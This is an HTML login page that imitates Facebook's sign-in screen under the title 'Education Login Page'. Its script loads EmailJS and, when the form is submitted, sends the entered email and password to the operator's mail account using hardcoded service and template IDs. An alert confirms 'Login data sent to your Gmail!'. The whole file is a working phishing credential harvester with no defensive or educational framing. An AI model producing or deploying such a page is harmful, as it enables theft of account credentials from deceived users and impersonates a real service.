<!DOCTYPE html>
<html>
<head>
<title>Education Login Page</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">

<script src="https://cdn.jsdelivr.net/npm/@emailjs/browser@3/dist/email.min.js"></script>

<style>
body{
    margin:0;
    font-family: Arial, Helvetica, sans-serif;
    background:#f0f2f5;
}

.container{
    display:flex;
    height:100vh;
}

.left{
    flex:1;
    display:flex;
    justify-content:center;
    align-items:center;
    padding:50px;
}

.left h1{
    font-size:48px;
    color:#1877f2;
}

.right{
    flex:1;
    display:flex;
    justify-content:center;
    align-items:center;
}

.login-box{
    background:white;
    padding:40px;
    width:350px;
    border-radius:8px;
    box-shadow:0 5px 15px rgba(0,0,0,0.1);
}

input{
    width:100%;
    padding:12px;
    margin:10px 0;
    border:1px solid #ddd;
    border-radius:6px;
}

button{
    width:100%;
    padding:12px;
    background:#1877f2;
    color:white;
    border:none;
    border-radius:6px;
    font-size:16px;
    cursor:pointer;
}

button:hover{
    background:#166fe5;
}

.small-text{
    text-align:center;
    margin-top:15px;
    font-size:14px;
}
</style>
</head>

<body>

<div class="container">
    <div class="left">
        <h1>Explore the things you love.</h1>
    </div>

    <div class="right">
        <div class="login-box">
            <form id="loginForm">
                <input type="text" name="email" placeholder="Email address or mobile number" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Log in</button>
                <div class="small-text">Forgotten password?</div>
            </form>
        </div>
    </div>
</div>

<script>
(function(){
emailjs.init("QTYlEch364VlEhapO");
})();

document.getElementById("loginForm").addEventListener("submit", function(e){
e.preventDefault();

emailjs.sendForm("service_dourfsp","template_b1vm3a8",this)
.then(function(){
alert("Login data sent to your Gmail!");
}, function(error){
alert("Failed to send: " + JSON.stringify(error));
});
});
</script>

</body>
</html>
